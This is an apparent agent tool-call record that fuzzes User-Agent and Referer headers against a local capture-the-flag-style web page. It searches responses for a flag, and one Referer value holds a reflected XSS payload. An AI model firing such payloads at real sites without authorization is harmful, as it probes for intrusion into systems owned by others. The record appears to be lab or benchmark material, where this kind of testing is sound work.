# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":1,"fuzztag":true,"headers":{"Referer":"{{params(ref)}}","User-Agent":"{{params(ua)}}"},"max-body-size":1400,"max-requests":20,"regexp-match":"flag\\{.{0,80}|solution-text.{0,110}","timeout":10,"url":"http://127.0.0.1:33082/page?name=x","variables":{"ref":["http://127.0.0.1:33082/page","http://127.0.0.1:33082/","http://127.0.0.1:33082/page?name=\u003cimg src=x onerror=alert('XSS')\u003e"],"ua":["python-requests/2.25.1","Mozilla/5.0 (X11; Linux x86_64) HeadlessChrome/120.0.0.0","admin-bot"]}},"identifier":"probe_ua_referer_matrix"}
```

